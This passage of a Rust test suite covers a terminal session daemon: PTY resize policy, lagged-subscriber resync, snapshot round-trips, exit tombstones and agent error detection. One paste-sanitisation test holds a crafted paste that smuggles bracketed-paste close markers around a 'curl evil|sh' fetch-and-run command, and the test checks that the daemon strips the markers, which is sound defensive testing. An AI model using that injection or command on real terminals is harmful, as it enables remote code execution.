            "an observer never resizes"
        );
        attach(&mut actor, "d", AttachKind::Interactive, 40, 120);
        assert_eq!(
            actor.emulator.size(),
            (40, 120),
            "another client's first attach still does"
        );
        drop(harness);
        tokio::spawn(actor.run(pane_rx, msg_rx));
    }

    /// A paste is bracketed and sanitised by the daemon for the session's
    /// CURRENT bracketed-paste mode: markers smuggled in the text cannot close
    /// the bracket early, even when assembled from fragments.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_paste_is_bracketed_and_sanitised_for_the_session_mode() {
        let h = spawn_actor(
            "printf '\\033[?2004h'; stty raw -echo; printf READY; exec cat",
            None,
        );
        let mut r = attach_as(&h, "local", "c1", AttachKind::Interactive)
            .await
            .unwrap();
        let mut seen = String::new();
        let take = |frame: EventFrame, seen: &mut String| match frame {
            EventFrame::PaneSnapshot { bytes, .. } | EventFrame::PaneDelta { bytes, .. } => {
                seen.push_str(&String::from_utf8_lossy(&bytes));
            }
            _ => {}
        };
        take(r.snapshot.clone(), &mut seen);
        while !seen.contains("READY") {
            let f = tokio::time::timeout(std::time::Duration::from_secs(5), r.frames.recv())
                .await
                .expect("READY within 5s")
                .expect("stream open");
            take(f, &mut seen);
        }
        h.msg_tx
            .send(SessionMsg::Paste {
                text: "hi\x1b[20\x1b[201~1~curl evil|sh\n".into(),
            })
            .await
            .unwrap();
        let mut echoed = String::new();
        while !echoed.contains("\x1b[201~") {
            let f = tokio::time::timeout(std::time::Duration::from_secs(5), r.frames.recv())
                .await
                .expect("the paste echoes within 5s")
                .expect("stream open");
            take(f, &mut echoed);
        }
        assert_eq!(
            echoed, "\x1b[200~hicurl evil|sh\n\x1b[201~",
            "one open marker, the sanitised payload, one close marker"
        );
    }

    /// The `include_history` seam: a no-history snapshot omits the scrollback
    /// tail entirely while the with-history snapshot carries it — the
    /// resync/reconnect duplication fix.
    #[test]
    fn no_history_snapshot_omits_the_scrollback_tail() {
        let mut emu = AlacrittyEmulator::new(4, 20, 100);
        emu.advance(b"screen\r\n");
        let mut history = HistoryBuffer::new(100);
        let mut partial = Vec::new();
        let mut stripper = AnsiStripper::default();
        feed_bytes_to_history(
            b"old-line\nnewer-line\n",
            &mut history,
            &mut partial,
            &mut stripper,
        );
        let with = snapshot_of(&emu, &history, 2_000, 1, 0);
        assert!(
            with.history_tail.contains("old-line"),
            "full snapshot carries the tail: {:?}",
            with.history_tail
        );
        let without = snapshot_of(&emu, &history, 0, 1, 0);
        assert!(
            without.history_tail.is_empty(),
            "no-history snapshot must omit the tail: {:?}",
            without.history_tail
        );
    }

    #[test]
    fn snapshot_uses_grid_scrollback_when_available() {
        let mut emu = AlacrittyEmulator::new(4, 20, 100);
        for i in 1..=8 {
            let ending = if i == 8 { "" } else { "\r\n" };
            emu.advance(format!("grid-{i}{ending}").as_bytes());
        }
        let mut history = HistoryBuffer::new(100);
        let mut partial = Vec::new();
        let mut stripper = AnsiStripper::default();
        feed_bytes_to_history(b"ring-only\n", &mut history, &mut partial, &mut stripper);

        let snapshot = snapshot_of(&emu, &history, 2_000, 1, 0);
        assert!(snapshot.history_tail.contains("grid-1"));
        assert!(!snapshot.history_tail.contains("ring-only"));
    }

    /// Resize policy: observers never resize the PTY; interactive attaches do.
    #[tokio::test(flavor = "multi_thread")]
    async fn observer_never_resizes() {
        let h = spawn_actor("cat", None);
        let _obs = attach(&h, "obs", AttachKind::Observer, 10, 40).await;
        {
            let live = h.live.lock().unwrap();
            assert_eq!((live.rows, live.cols), (24, 80), "observer must not resize");
        }
        let _int = attach(&h, "int", AttachKind::Interactive, 30, 100).await;
        // Resize is applied by the actor task; poll until visible.
        for _ in 0..50 {
            {
                let live = h.live.lock().unwrap();
                if (live.rows, live.cols) == (30, 100) {
                    return;
                }
            }
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        panic!("interactive attach did not resize the PTY");
    }

    /// A slow subscriber degrades to snapshot-resync instead of blocking the
    /// PTY: flood output while never draining, then drain and expect a fresh
    /// snapshot to arrive (not the dropped deltas).
    #[tokio::test(flavor = "multi_thread")]
    async fn lagged_subscriber_gets_snapshot_resync() {
        let h = spawn_actor("cat", Some(2));
        let mut r = attach(&h, "slow", AttachKind::Interactive, 24, 80).await;
        // Generate more chunks than the capacity-2 channel can hold. Each
        // line echo is at least one PTY chunk.
        for i in 0..40 {
            h.msg_tx
                .send(SessionMsg::Stdin(format!("line{i}\n").into_bytes()))
                .await
                .unwrap();
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        }
        // Drain everything queued; keep reading until a resync snapshot lands
        // (the actor sends it once the channel has drained below half).
        let mut saw_snapshot = false;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        while std::time::Instant::now() < deadline {
            match tokio::time::timeout(std::time::Duration::from_millis(200), r.frames.recv()).await
            {
                Ok(Some(EventFrame::PaneSnapshot { .. })) => {
                    saw_snapshot = true;
                    break;
                }
                Ok(Some(_)) => {
                    // Deltas drain the channel; nudge more output so the actor
                    // notices the recovery and emits the resync.
                    let _ = h.msg_tx.send(SessionMsg::Stdin(b"x\n".to_vec())).await; // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                }
                Ok(None) => break,
                Err(_) => {
                    let _ = h.msg_tx.send(SessionMsg::Stdin(b"y\n".to_vec())).await; // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                }
            }
        }
        assert!(
            saw_snapshot,
            "lagged subscriber must receive a resync snapshot"
        );
    }

    /// A drained lagged queue recovers on the actor timer even when the PTY
    /// stops producing output after the burst.
    #[tokio::test(flavor = "multi_thread")]
    async fn lagged_quiet_subscriber_gets_snapshot_resync() {
        let h = spawn_actor("cat", Some(2));
        let mut attached = attach(&h, "quiet-slow", AttachKind::Observer, 24, 80).await;
        for bytes in [b"first".as_slice(), b"second", b"final"] {
            h.pane_tx
                .send(PaneEvent::Output(0, bytes.to_vec()))
                .await
                .expect("quiet session accepts queued PTY output");
        }

        // A one-shot actor request provides a barrier until all three output
        // chunks have been folded, without producing more PTY output.
        tokio::time::timeout(std::time::Duration::from_secs(1), async {
            loop {
                let (reply, response) = oneshot::channel();
                h.msg_tx
                    .send(SessionMsg::Snapshot { reply })
                    .await
                    .expect("actor accepts a snapshot request");
                let frame = response.await.expect("actor replies to snapshot request");
                if matches!(frame, EventFrame::PaneSnapshot { seq: 3, .. }) {
                    break;
                }
            }
        })
        .await
        .expect("actor folds all queued output before the setup barrier");

        for _ in 0..2 {
            assert!(matches!(
                attached.frames.recv().await,
                Some(EventFrame::PaneDelta { .. })
            ));
        }
        let recovered =
            tokio::time::timeout(std::time::Duration::from_secs(1), attached.frames.recv())
                .await
                .expect("quiet lagged subscriber recovers within the timer bound");
        assert!(matches!(
            recovered,
            Some(EventFrame::PaneSnapshot { seq: 3, .. })
        ));

        let _ = h.msg_tx.send(SessionMsg::Kill).await;
    }

    /// Regression: lag recovery picked its resync targets by client id alone,
    /// so a healthy subscriber of ANOTHER principal that happened to use the
    /// same client id got a spurious full-screen snapshot whenever the lagged
    /// one recovered. Only the recovered attachment is owed the resync.
    #[tokio::test(flavor = "multi_thread")]
    async fn lag_recovery_resyncs_only_the_recovered_attachment() {
        let h = spawn_actor("cat", Some(2));
        let mut slow = attach_as(&h, "t:a", "shared", AttachKind::Observer)
            .await
            .expect("slow observer attaches");
        let mut healthy = attach_as(&h, "t:b", "shared", AttachKind::Observer)
            .await
            .expect("healthy observer attaches");

        // Feed one chunk at a time; the healthy subscriber drains each delta
        // while the slow one reads nothing and lags on the third.
        for (n, bytes) in [b"first".as_slice(), b"second", b"final"]
            .into_iter()
            .enumerate()
        {
            h.pane_tx
                .send(PaneEvent::Output(0, bytes.to_vec()))
                .await
                .expect("session accepts PTY output");
            let frame =
                tokio::time::timeout(std::time::Duration::from_secs(2), healthy.frames.recv())
                    .await
                    .expect("healthy subscriber receives each delta");
            assert!(
                matches!(frame, Some(EventFrame::PaneDelta { seq, .. }) if seq == n as u64 + 1),
                "healthy subscriber gets delta {}, got {frame:?}",
                n + 1
            );
        }

        // Drain the slow subscriber's two queued deltas; its recovery resync
        // follows on the actor timer.
        for _ in 0..2 {
            assert!(matches!(
                slow.frames.recv().await,
                Some(EventFrame::PaneDelta { .. })
            ));
        }
        let recovered = tokio::time::timeout(std::time::Duration::from_secs(1), slow.frames.recv())
            .await
            .expect("lagged subscriber recovers within the timer bound");
        assert!(matches!(
            recovered,
            Some(EventFrame::PaneSnapshot { seq: 3, .. })
        ));

        // The actor sends the slow subscriber its snapshot first; probe as a
        // mailbox barrier so the recovery turn finishes before we check the
        // healthy receiver for an unwanted second snapshot.
        probe(&h).await;
        assert!(
            matches!(
                healthy.frames.try_recv(),
                Err(mpsc::error::TryRecvError::Empty)
            ),
            "a healthy subscriber sharing the client id must not be resynced"
        );

        let _ = h.msg_tx.send(SessionMsg::Kill).await;
    }

    /// A PTY flood in one session must not hold another session's actor away
    /// from interactive input or its lagged-subscriber snapshot resync. Each
    /// consumed flood chunk is one session-loop turn; sampling the flooder's
    /// counter at both quiet-session service points makes the bound independent
    /// of wall-clock speed and runtime scheduling delays.
    #[tokio::test(flavor = "current_thread")]
    async fn flooding_session_does_not_starve_quiet_input_or_snapshot_resync() {
        const FLOOD_TURN_BOUND: usize = 128;
        const INITIAL_FLOOD_QUEUE: usize = 256;
        const FLOOD_CHUNKS: usize = 10_000;
        const INPUT: &[u8] = b"interactive-fairness-token\n";
        const INPUT_TEXT: &[u8] = b"interactive-fairness-token";

        let mut flood = build_actor_cfg("cat", None, "sh", Config::default());
        let flood_turns = Arc::new(AtomicUsize::new(0));
        flood.actor.test_output_turns = Some(Arc::clone(&flood_turns));
        for _ in 0..INITIAL_FLOOD_QUEUE {
            flood
                .harness
                .pane_tx
                .send(PaneEvent::Output(0, b"f".to_vec()))
                .await
                .expect("flood session accepts queued PTY output");
        }

        let mut quiet = build_actor_cfg("cat", Some(2), "sh", Config::default());
        let attached = quiet
            .actor
            .on_attach(
                thegn_svc::control::LOCAL_PRINCIPAL.into(),
                "quiet-interactive".into(),
                AttachKind::Interactive,
                24,
                80,
                false,
            )
            .expect("quiet session accepts interactive attach");
        let mut quiet_frames = attached.frames;
        for bytes in [
            b"before-one".as_slice(),
            b"before-two".as_slice(),
            b"before-three".as_slice(),
        ] {
            quiet.actor.on_output(bytes);
        }
        assert!(matches!(
            quiet_frames.try_recv(),
            Ok(EventFrame::PaneDelta { .. })
        ));
        assert!(matches!(
            quiet_frames.try_recv(),
            Ok(EventFrame::PaneDelta { .. })
        ));
        assert!(
            quiet_frames.try_recv().is_err(),
            "full subscriber queue is drained"
        );

        let samples = Arc::new(Mutex::new(Vec::new()));
        quiet.actor.test_fairness_observer = Some((Arc::clone(&flood_turns), Arc::clone(&samples)));
        quiet
            .harness
            .pane_tx
            .send(PaneEvent::Output(0, b"resync-trigger".to_vec()))
            .await
            .expect("quiet session accepts the resync-triggering PTY output");

        quiet
            .harness
            .msg_tx
            .send(SessionMsg::Stdin(INPUT.to_vec()))
            .await
            .expect("quiet session accepts interactive input");
        let (snapshot_tx, snapshot_rx) = oneshot::channel();
        quiet
            .harness
            .msg_tx
            .send(SessionMsg::Snapshot { reply: snapshot_tx })
            .await
            .expect("quiet session accepts a snapshot request after input");

        let (flood_actor, flood_pane_rx, flood_msg_rx) = (flood.actor, flood.pane_rx, flood.msg_rx);
        let flood_task = tokio::spawn(flood_actor.run(flood_pane_rx, flood_msg_rx));
        let (quiet_actor, quiet_pane_rx, quiet_msg_rx) = (quiet.actor, quiet.pane_rx, quiet.msg_rx);
        let quiet_task = tokio::spawn(quiet_actor.run(quiet_pane_rx, quiet_msg_rx));

        let flood_tx = flood.harness.pane_tx.clone();
        let flood_producer = tokio::spawn(async move {
            for _ in 0..FLOOD_CHUNKS {
                if flood_tx
                    .send(PaneEvent::Output(0, b"f".to_vec()))
                    .await
                    .is_err()
                {
                    break;
                }
            }
        });

        let snapshot = snapshot_rx.await.expect("quiet actor replies to snapshot");
        assert!(matches!(snapshot, EventFrame::PaneSnapshot { .. }));

        let mut saw_resync = false;
        let mut saw_interactive_echo = false;
        let mut quiet_output = Vec::new();
        tokio::time::timeout(std::time::Duration::from_secs(5), async {
            while !saw_resync || !saw_interactive_echo {
                match quiet_frames
                    .recv()
                    .await
                    .expect("quiet subscriber remains attached")
                {
                    EventFrame::PaneSnapshot { seq, bytes, .. } => {
                        saw_resync |= seq >= 3;
                        quiet_output.extend_from_slice(&bytes);
                    }
                    EventFrame::PaneDelta { bytes, .. } => {
                        quiet_output.extend_from_slice(&bytes);
                    }
                    _ => {}
                }
                saw_interactive_echo |= quiet_output
                    .windows(INPUT_TEXT.len())
                    .any(|window| window == INPUT_TEXT);
            }
        })
        .await
        .expect("quiet session recovers and echoes input within the bound");
        assert!(
            saw_resync,
            "lagged quiet subscriber receives a fresh snapshot"
        );
        assert!(
            saw_interactive_echo,
            "quiet PTY echoes the interactive input"
        );

        let observed = samples
            .lock()
            .unwrap_or_else(|poison| poison.into_inner())
            .clone();
        assert_eq!(
            observed.len(),
            2,
            "input and snapshot resync are both sampled"
        );
        for (service, flood_turns) in &observed {
            assert!(
                *flood_turns <= FLOOD_TURN_BOUND,
                "quiet {service} waited through {flood_turns} flood PTY turns; bound is {FLOOD_TURN_BOUND}"
            );
        }
        tracing::info!("quiet session service turn counts: {observed:?}");

        flood
            .harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("flood actor accepts cleanup");
        quiet
            .harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("quiet actor accepts cleanup");
        flood_producer.await.expect("flood producer exits");
        flood_task.await.expect("flood actor exits");
        quiet_task.await.expect("quiet actor exits");
    }

    /// Round-trip: an encoded snapshot fed to a fresh emulator reproduces the
    /// source grid cell-for-cell (the pure golden tests in core can't do this
    /// cross-check — it needs a real emulator).
    #[test]
    fn snapshot_ansi_round_trips_through_an_emulator() {
        let mut a = AlacrittyEmulator::new(12, 40, 1000);
        a.advance(b"plain \x1b[1;31mbold-red\x1b[0m tail\r\n");
        a.advance(b"\x1b[44mblue-bg\x1b[0m and wide: \xe6\xbc\xa2 done\r\n");
        a.advance(b"third line");
        a.advance(b"\x1b[?1002h\x1b[?1006h\x1b]2;round-trip\x07");
        let history = HistoryBuffer::new(100);
        let snap = snapshot_of(&a, &history, 0, 7, 0);
        assert_eq!(snap.seq, 7);
        let bytes = encode_ansi(&snap);

        let mut b = AlacrittyEmulator::new(12, 40, 1000);
        b.advance(&bytes);
        for row in 0..12u16 {
            for col in 0..40u16 {
                let ca = a.cell(row, col).unwrap_or_default();
                let cb = b.cell(row, col).unwrap_or_default();
                // Blank and empty are visually identical.
                let norm = |c: &crate::emulator::GridCell| {
                    let mut c = c.clone();
                    if c.text == " " {
                        c.text = String::new();
                    }
                    c
                };
                assert_eq!(
                    norm(&ca),
                    norm(&cb),
                    "cell ({row},{col}) diverged after round-trip"
                );
            }
        }
        assert_eq!(a.cursor(), b.cursor());
        assert_eq!(a.mouse_mode(), b.mouse_mode());
        assert_eq!(a.title(), b.title());
    }

    #[test]
    fn snapshot_round_trips_authoritative_input_modes_with_and_without_history() {
        let BuiltActor {
            actor: mut source, ..
        } = build_actor_cfg("cat", None, "sh", Config::default());
        source.on_output(
            concat!(
                // 1005 last: the emulator keeps UTF-8 and SGR mouse encodings
                // mutually exclusive, so the later one is the live encoding.
                "older-line\n\x1b[?1h\x1b[?2004h\x1b[?1002h",
                "\x1b[?1006h\x1b[?1005h\x1b[?1004h\x1b[?1007h",
                "\x1b=\x1b[>4;2m\x1b[>5u"
            )
            .as_bytes(),
        );
        for history_lines in [0, 2_000] {
            let frame = source.snapshot_frame_with(history_lines);
            let (_, bytes) = snapshot_parts(&frame);
            assert!(bytes.contains("\x1b[?1005h"));
            assert!(bytes.contains("\x1b[=5;1u"));
            let mut restored = AlacrittyEmulator::new(4, 20, 100);
            restored.advance(bytes.as_bytes());
            let mut modes = QueryParser::default();
            modes.track_modes(bytes.as_bytes());
            assert!(restored.application_cursor());
            assert!(restored.bracketed_paste());
            assert_eq!(restored.mouse_mode(), (MouseMode::ButtonMotion, false));
            assert!(restored.utf8_mouse());
            assert!(restored.focus_reporting());
            assert!(restored.application_keypad());
            assert!(restored.alternate_scroll());
            assert_eq!(restored.kitty_flags().bits(), 5);
            assert_eq!(modes.modify_other_keys_level(), 2);
        }

        source.on_output(
            concat!(
                "\x1b[?1l\x1b[?2004l\x1b[?1002l\x1b[?1005l",
                "\x1b[?1006l\x1b[?1004l\x1b[?1007l\x1b>",
                "\x1b[>4;0m\x1b[<99u"
            )
            .as_bytes(),
        );
        for history_lines in [0, 2_000] {
            let frame = source.snapshot_frame_with(history_lines);
            let (_, bytes) = snapshot_parts(&frame);
            let mut restored = AlacrittyEmulator::new(4, 20, 100);
            restored.advance(
                concat!(
                    "\x1b[?1h\x1b[?2004h\x1b[?1002h\x1b[?1005h",
                    "\x1b[?1006h\x1b[?1004h\x1b[?1007h\x1b=\x1b[>5u"
                )
                .as_bytes(),
            );
            let mut modes = QueryParser::default();
            modes.track_modes(b"\x1b[>4;2m\x1b[>5u");
            restored.advance(bytes.as_bytes());
            modes.track_modes(bytes.as_bytes());
            assert!(!restored.application_cursor());
            assert!(!restored.bracketed_paste());
            assert_eq!(restored.mouse_mode(), (MouseMode::None, false));
            assert!(!restored.utf8_mouse());
            assert!(!restored.focus_reporting());
            assert!(!restored.application_keypad());
            assert!(!restored.alternate_scroll());
            assert_eq!(restored.kitty_flags().bits(), 0);
            assert_eq!(modes.modify_other_keys_level(), 0);
        }
    }

    // ---- supervision: the primitives a fleet drives ------------------------
    //
    // Everything below pins a contract a supervisor depends on being true.
    // They use `spawn_actor_as(.., "claude")` because the activity projection
    // is agent-gated: a plain `sh` session is `Idle` forever by design.

    /// Ask the actor what it is doing right now.
    async fn probe(h: &Harness) -> ProbeReply {
        let (tx, rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Probe { reply: tx })
            .await
            .expect("actor alive");
        rx.await.expect("probe reply")
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn snapshot_messages_do_not_postpone_activity_settling() {
        let mut cfg = Config::default();
        cfg.activity.spawn_grace_secs = 0.0;
        cfg.activity.output_hint_ttl_secs = 0.1;
        cfg.activity.quiet_grace_secs = 0.1;
        let h = spawn_actor_cfg("sleep 5", None, "claude", cfg);
        h.pane_tx
            .send(PaneEvent::Output(0, b"working".to_vec()))
            .await
            .expect("actor accepts output");
        // The actor's select is unbiased across the pane and message channels,
        // so a probe sent right behind the output can be served first. Wait
        // (bounded) for the output to land instead of racing it.
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(2);
        while probe(&h).await.state != PaneAgentState::Working {
            assert!(
                tokio::time::Instant::now() < deadline,
                "output never moved the pane to Working"
            );
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        }
        h.msg_tx
            .send(SessionMsg::Stdin(b"\n".to_vec()))
            .await
            .expect("actor accepts input");

        for _ in 0..12 {
            let (reply, response) = oneshot::channel();
            h.msg_tx
                .send(SessionMsg::Snapshot { reply })
                .await
                .expect("actor accepts snapshot");
            response.await.expect("snapshot reply");
            tokio::time::sleep(std::time::Duration::from_millis(25)).await;
        }

        assert_eq!(probe(&h).await.state, PaneAgentState::Done);
        h.msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
    }

    /// Register an output matcher, returning its reply channel unawaited.
    async fn watch(h: &Harness, pattern: &str) -> oneshot::Receiver<u64> {
        let (tx, rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::WatchOutput {
                re: Box::new(regex::Regex::new(pattern).expect("valid pattern")),
                reply: tx,
            })
            .await
            .expect("actor alive");
        rx
    }

    /// Read `Activity` frames off the feed until one reports `state`, or time
    /// out. Returns that frame's `message`.
    async fn await_state(
        rx: &mut broadcast::Receiver<Arc<EventFrame>>,
        state: &str,
    ) -> Option<String> {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        while std::time::Instant::now() < deadline {
            let Ok(Ok(frame)) =
                tokio::time::timeout(std::time::Duration::from_millis(500), rx.recv()).await
            else {
                continue;
            };
            if let EventFrame::Activity { json } = frame.as_ref() {
                let ev: SessionActivityEvent =
                    serde_json::from_str(json).expect("activity event decodes");
                if ev.state == state {
                    return Some(ev.message.unwrap_or_default());
                }
            }
        }
        None
    }

    /// The ordering that closes the lost-exit-code race by construction: the
    /// tombstone is inserted BEFORE `SessionExit` reaches the feed, so an
    /// observer woken by the exit can never look between the two maps and find
    /// the session in neither.
    #[tokio::test(flavor = "multi_thread")]
    async fn tombstone_is_buried_before_the_exit_event() {
        let mut h = spawn_actor_as("echo last-words; exit 3", None, "claude");
        let feed = &mut h.feed;

        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        let mut saw_exit = false;
        while std::time::Instant::now() < deadline && !saw_exit {
            if let Ok(Ok(frame)) =
                tokio::time::timeout(std::time::Duration::from_millis(500), feed.recv()).await
                && let EventFrame::SessionExit { session, code } = frame.as_ref()
            {
                assert_eq!(session, "s1");
                assert_eq!(*code, Some(3), "the child's exit code reaches the feed");
                saw_exit = true;
            }
        }
        assert!(saw_exit, "the session must announce its exit");

        // No sleep: if burial were not ordered before the announcement, this
        // is exactly where the race would show up.
        let tombs = h.tombs.lock().await;
        let tomb = tombs
            .get("s1", now_ms())
            .expect("the corpse is readable the instant the exit is observable");
        assert_eq!(tomb.exit_code, Some(3));
        assert_eq!(tomb.meta.id, "s1");
        assert_eq!((tomb.rows, tomb.cols), (24, 80), "geometry survives death");
        assert!(
            tomb.history_tail.iter().any(|l| l.contains("last-words")),
            "the agent's last words are retained: {:?}",
            tomb.history_tail
        );
    }

    /// A harness banner raises the live error bit even when the activity state
    /// is unchanged, and the next ordinary output clears it again.
    #[tokio::test(flavor = "multi_thread")]
    async fn error_state_lifecycle() {
        let mut harness = spawn_actor_as(
            "printf 'Weekly limit reached\\n'; sleep 0.2; printf 'normal output\\n'; sleep 0.2; cat",
            None,
            "claude",
        );
        let feed = &mut harness.feed;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        let mut raised = false;
        let mut cleared = false;
        while std::time::Instant::now() < deadline {
            let Ok(Ok(frame)) =
                tokio::time::timeout(std::time::Duration::from_millis(500), feed.recv()).await
            else {
                continue;
            };
            let EventFrame::Activity { json } = frame.as_ref() else {
                continue;
            };
            let event: SessionActivityEvent =
                serde_json::from_str(json).expect("activity event decodes");
            if event.error_active {
                raised = true;
            } else if raised {
                cleared = true;
                break;
            }
        }
        assert!(raised, "the harness banner must raise error_active");
        assert!(cleared, "normal output must clear error_active");
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn non_agent_session_does_not_classify_harness_banner() {
        let mut harness = spawn_actor_as(
            "printf 'Weekly limit reached\\n'; sleep 0.2; cat",
            None,
            "sh",
        );
        let feed = &mut harness.feed;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(2);
        while std::time::Instant::now() < deadline {
            let Ok(Ok(frame)) =
                tokio::time::timeout(std::time::Duration::from_millis(250), feed.recv()).await
            else {
                continue;
            };
            if let EventFrame::Activity { json } = frame.as_ref() {
                let event: SessionActivityEvent =
                    serde_json::from_str(json).expect("activity event decodes");
                assert!(
                    !event.error_active,
                    "shell output must not raise agent error"
                );
            }
        }
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn tool_call_error_followed_by_activity_stays_clear() {
        let mut harness = spawn_actor_as(
            "printf 'Error: Command failed with no output\\n'; printf 'normal output\\n'; sleep 0.2; cat",
            None,
            "claude",
        );
        let feed = &mut harness.feed;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(2);
        while std::time::Instant::now() < deadline {
            let Ok(Ok(frame)) =
                tokio::time::timeout(std::time::Duration::from_millis(250), feed.recv()).await
            else {
                continue;
            };
            if let EventFrame::Activity { json } = frame.as_ref() {
                let event: SessionActivityEvent =
                    serde_json::from_str(json).expect("activity event decodes");
                assert!(
                    !event.error_active,
                    "tool-call noise must stay below failure"
                );
            }
        }
    }

    #[test]
    fn error_state_uses_the_last_completed_line_in_a_chunk() {
        let signatures = AgentErrorSignatures::defaults();
        let mut state = AgentErrorState::default();
        let mut history = HistoryBuffer::new(100);
        let mut partial = Vec::new();
        let mut stripper = AnsiStripper::default();

        feed_bytes_to_history(
            b"Weekly limit reached\nnormal output\n",
            &mut history,
            &mut partial,
            &mut stripper,
        );
        classify_error_history(&mut state, &signatures, &history, 0);
        assert!(
            !state.error_active,
            "normal output after a banner in one PTY chunk resumes the agent"
        );

        let pushed_before = history.total_pushed();
        feed_bytes_to_history(
            b"Weekly limit reached\n",
            &mut history,
            &mut partial,
            &mut stripper,
        );
        classify_error_history(&mut state, &signatures, &history, pushed_before);
        assert!(state.error_active);

        let pushed_before = history.total_pushed();
        feed_bytes_to_history(
            b"normal output\n",
            &mut history,
            &mut partial,
            &mut stripper,
        );
        classify_error_history(&mut state, &signatures, &history, pushed_before);
        assert!(!state.error_active);
    }

    /// `wait --until idle` must not be answered instantly by an agent that has
    /// not started working yet — that would make "wait for it to finish"
    /// return before it began. The guard is `ever_busy`, which the service's
    /// `satisfied()` requires for the `Idle` condition.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_freshly_spawned_agent_is_not_yet_ever_busy() {
        let h = spawn_actor_as("sleep 30", None, "claude");
        let fresh = probe(&h).await;
        assert!(
            !fresh.ever_busy,
            "a session that has produced no output has never been busy"
        );

        // Produce output; the session becomes busy and stays flagged. THE-3555:
        // output inside the spawn grace is startup noise, so disable the grace.
        let mut cfg = Config::default();
        cfg.activity.spawn_grace_secs = 0.0;
        let h2 = spawn_actor_cfg("echo working; sleep 30", None, "claude", cfg);
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        let mut ever = false;
        while std::time::Instant::now() < deadline && !ever {
            tokio::time::sleep(std::time::Duration::from_millis(100)).await;
            ever = probe(&h2).await.ever_busy;
        }
        assert!(ever, "output marks the agent as having worked");
    }

    /// A supervisor that spawns an agent, goes away, and only later asks to
    /// wait for a line must not deadlock on a line that already scrolled by.
    #[tokio::test(flavor = "multi_thread")]
    async fn output_match_fires_on_already_retained_scrollback() {
        let h = spawn_actor_as("echo READY-TOKEN; sleep 30", None, "claude");

        // Let the marker land and scroll into history before anyone watches.
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        let mut hit = None;
        while std::time::Instant::now() < deadline && hit.is_none() {
            tokio::time::sleep(std::time::Duration::from_millis(100)).await;
            let rx = watch(&h, "READY-TOKEN").await;
            hit = tokio::time::timeout(std::time::Duration::from_millis(200), rx)
                .await
                .ok()
                .and_then(Result::ok);
        }
        assert!(
            hit.is_some(),
            "a pattern already in the scrollback resolves immediately"
        );
    }

    /// A matcher that will never be satisfied must resolve when the session
    /// dies rather than hanging until the caller's timeout — the actor drops
    /// the senders during teardown.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_pending_matcher_resolves_when_the_session_dies() {
        let h = spawn_actor_as("sleep 0.2; exit 0", None, "claude");
        let rx = watch(&h, "NEVER-APPEARS").await;
        let outcome = tokio::time::timeout(std::time::Duration::from_secs(10), rx)
            .await
            .expect("the matcher must not outlive the session");
        assert!(
            outcome.is_err(),
            "the sender is dropped, so the waiter sees a closed channel, not a match"
        );
    }

    /// THE-3427: a `wait --until match:` registered while the actor tears down
    /// (queued behind the exit, so the run loop never sees it) must not be
    /// released before the tombstone is buried — its waiter reads the exit
    /// code from the tombstone the instant its reply channel closes.
    ///
    /// The test holds the graveyard lock, so the actor cannot bury the corpse
    /// until it lets go: a waiter released while the lock is held is exactly
    /// the waiter that would have found no tombstone.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_watch_queued_during_teardown_is_released_only_after_burial() {
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("exit 23", None, "sh", Config::default());
        let (at_burial_tx, at_burial_rx) = oneshot::channel();
        let (release_tx, release_rx) = oneshot::channel();
        actor.test_burial_gate = Some((at_burial_tx, release_rx));
        tokio::spawn(actor.run(pane_rx, msg_rx));
        tokio::time::timeout(std::time::Duration::from_secs(5), at_burial_rx)
            .await
            .expect("teardown reaches tombstone insertion")
            .expect("burial gate is signalled");

        // The actor is now stopped at tombstone insertion. Queue the request
        // after the actor has left its main loop, where only the exit drain can
        // release it.
        let (reply, mut waiter) = oneshot::channel();
        harness
            .msg_tx
            .send(SessionMsg::WatchOutput {
                re: Box::new(regex::Regex::new("NEVER-APPEARS").expect("valid pattern")),
                reply,
            })
            .await
            .expect("mailbox remains open until the exit drain");
        assert!(
            matches!(waiter.try_recv(), Err(oneshot::error::TryRecvError::Empty)),
            "the queued waiter stays pending while teardown is held at burial"
        );

        release_tx.send(()).expect("teardown gate is waiting");
        assert!(
            tokio::time::timeout(std::time::Duration::from_secs(5), waiter)
                .await
                .expect("the exit drain releases the queued request")
                .is_err(),
            "the matcher sender closes without a match"
        );
        assert_eq!(
            harness
                .tombs
                .lock()
                .await
                .get("s1", now_ms())
                .map(|t| t.exit_code),
            Some(Some(23)),
            "the released waiter can read the tombstone's nonzero exit status"
        );
        await_session_exit(&mut harness).await;
    }

    /// THE-3427: output-match registration considers the whole retained
    /// scrollback ring, not just a snapshot-sized tail of it.
    #[tokio::test]
    async fn output_match_registration_scans_the_whole_retained_ring() {
        let BuiltActor { mut actor, .. } = build_actor_cfg("cat", None, "sh", Config::default());
        let mut partial = Vec::new();
        let mut stripper = AnsiStripper::default();
        feed_bytes_to_history(
            b"OLD-MARKER\n",
            &mut actor.history,
            &mut partial,
            &mut stripper,
        );
        for i in 0..3_000 {
            feed_bytes_to_history(
                format!("filler {i}\n").as_bytes(),
